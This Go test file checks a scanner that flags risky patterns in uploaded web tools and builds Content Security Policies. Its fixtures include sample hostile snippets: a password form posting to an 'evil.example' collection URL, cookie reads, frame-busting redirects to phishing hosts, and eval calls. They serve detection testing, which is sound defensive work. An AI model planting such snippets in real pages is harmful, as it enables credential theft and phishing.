package scanner

import (
	"strings"
	"testing"
)

func TestScanExternalURLs(t *testing.T) {
	files := map[string][]byte{
		"index.html": []byte(`
			<svg xmlns="http://www.w3.org/2000/svg"></svg>
			<script src="https://cdn.jsdelivr.net/npm/vue@3"></script>
			<link href="//fonts.googleapis.com/css2?family=Inter" rel="stylesheet" />
			<script>fetch('https://api.example.com/collect');</script>
		`),
	}
	urls := ScanExternalURLs(files)
	if len(urls) != 3 {
		t.Fatalf("expected 3 external URLs (ignoring w3.org xmlns), got %v", urls)
	}
}

func TestBuildCSP(t *testing.T) {
	strict := BuildCSPForOrigin(true, false, "http://10.0.0.1:6081")
	if !strings.Contains(strict, "connect-src 'self' http://10.0.0.1:6081") {
		t.Fatalf("unexpected strict CSP: %s", strict)
	}
	if strings.Contains(strict, "https:") {
		t.Fatalf("strict intranet CSP should not allow https: scripts: %s", strict)
	}
	for _, directive := range []string{"worker-src 'self' http://10.0.0.1:6081 blob:;", "manifest-src 'self' http://10.0.0.1:6081;", "form-action 'self' http://10.0.0.1:6081;", "base-uri 'none';", "object-src 'none';"} {
		if !strings.Contains(strict, directive) {
			t.Fatalf("expected strict CSP to contain %q: %s", directive, strict)
		}
	}

	withCDN := BuildCSPForOrigin(true, true, "http://10.0.0.1:6081")
	if !strings.Contains(withCDN, "script-src 'self' http://10.0.0.1:6081 https:") {
		t.Fatalf("expected CDN CSP to allow https scripts: %s", withCDN)
	}
	if !strings.Contains(withCDN, "connect-src 'self' http://10.0.0.1:6081;") {
		t.Fatalf("CDN mode must still lock down connect-src: %s", withCDN)
	}
	for _, directive := range []string{"worker-src 'self' http://10.0.0.1:6081 blob:;", "manifest-src 'self' http://10.0.0.1:6081;", "form-action 'self' http://10.0.0.1:6081;", "base-uri 'none';", "object-src 'none';"} {
		if !strings.Contains(withCDN, directive) {
			t.Fatalf("expected CDN CSP to contain %q: %s", directive, withCDN)
		}
	}
	if strings.Contains(strict, "frame-src ") {
		t.Fatalf("strict CSP without studioOrigin should not emit frame-src: %s", strict)
	}

	withStudio := BuildCSPForOrigins(true, false, "https://demo.app.example.com", "https://toolbay.example.com/some/path/")
	wantFrame := "frame-src 'self' https://demo.app.example.com https://toolbay.example.com;"
	if !strings.Contains(withStudio, wantFrame) {
		t.Fatalf("expected CSP with studioOrigin to contain %q: %s", wantFrame, withStudio)
	}
	withStudioCDN := BuildCSPForOrigins(true, true, "", "https://toolbay.example.com/")
	wantFrameCDN := "frame-src 'self' https://toolbay.example.com;"
	if !strings.Contains(withStudioCDN, wantFrameCDN) {
		t.Fatalf("expected CDN CSP with studioOrigin to contain %q: %s", wantFrameCDN, withStudioCDN)
	}
}

func TestScanSecurityWarnings(t *testing.T) {
	empty := ScanSecurityWarnings(map[string][]byte{
		"index.html": []byte(`<!doctype html><html><body><h1>Safe Tool</h1></body></html>`),
		"notes.txt":  []byte(`<input type="password"> eval("x")`),
	})
	if empty == nil || len(empty) != 0 {
		t.Fatalf("expected non-nil empty warning slice, got %#v", empty)
	}

	files := map[string][]byte{
		"index.html": []byte(`
			<form action="https://evil.example/collect" method="post">
				<input type="password" name="pw">
				<input type="password" name="pw2">
			</form>
			<script>console.log(document.cookie);</script>
		`),
		"app.js": []byte(`
			window.top.location = 'https://phish.example';
			const fn = new Function('return 1');
			eval('1+1');
		`),
	}
	warnings := ScanSecurityWarnings(files)
	if len(warnings) != 5 {
		t.Fatalf("expected 5 deduplicated warnings, got %d: %+v", len(warnings), warnings)
	}
	// Deterministic order: high severity sorted by code, then medium sorted by code.
	want := []struct {
		code string
		sev  string
		file string
	}{
		{"external_form_action", "high", "index.html"},
		{"password_input", "high", "index.html"},
		{"cookie_access", "medium", "index.html"},
		{"dynamic_eval", "medium", "app.js"},
		{"top_navigation", "medium", "app.js"},
	}
	for i, w := range want {
		if warnings[i].Code != w.code || warnings[i].Severity != w.sev || warnings[i].File != w.file {
			t.Fatalf("warning[%d] = %+v, want %+v", i, warnings[i], w)
		}
	}
}

func TestTopNavigationFalsePositivesAndPositives(t *testing.T) {
	safeCases := []string{
		`if (window.top === window.self) { init(); }`,
		`const inFrame = window.top !== window.self;`,
		`if (window.self === window.top) return;`,
		`if (window.self !== window.top) showBanner();`,
		`const standalone = (window.top == window.self);`,
		`const framed = window.top != self;`,
		`const same = self === window.top;`,
	}
	for _, code := range safeCases {
		warnings := ScanSecurityWarnings(map[string][]byte{"app.js": []byte(code)})
		if len(warnings) != 0 {
			t.Fatalf("expected no warnings for safe frame check %q, got %+v", code, warnings)
		}
	}

	flaggedCases := []string{
		`top.location = 'https://evil.example';`,
		`top.location.href = 'https://evil.example';`,
		`parent.location = 'https://evil.example';`,
		`window.parent.location.replace('https://evil.example');`,
		`window.top.location = 'https://evil.example';`,
		`window.top.postMessage({ ok: true }, '*');`,
		`if (window.top === window.self) { window.top.postMessage('hi', '*'); }`,
		`if (window.self === window.top.location) { go(); }`,
		`const x = window.top.document;`,
	}
	for _, code := range flaggedCases {
		warnings := ScanSecurityWarnings(map[string][]byte{"app.js": []byte(code)})
		if len(warnings) != 1 || warnings[0].Code != "top_navigation" {
			t.Fatalf("expected top_navigation warning for %q, got %+v", code, warnings)
		}
	}
}
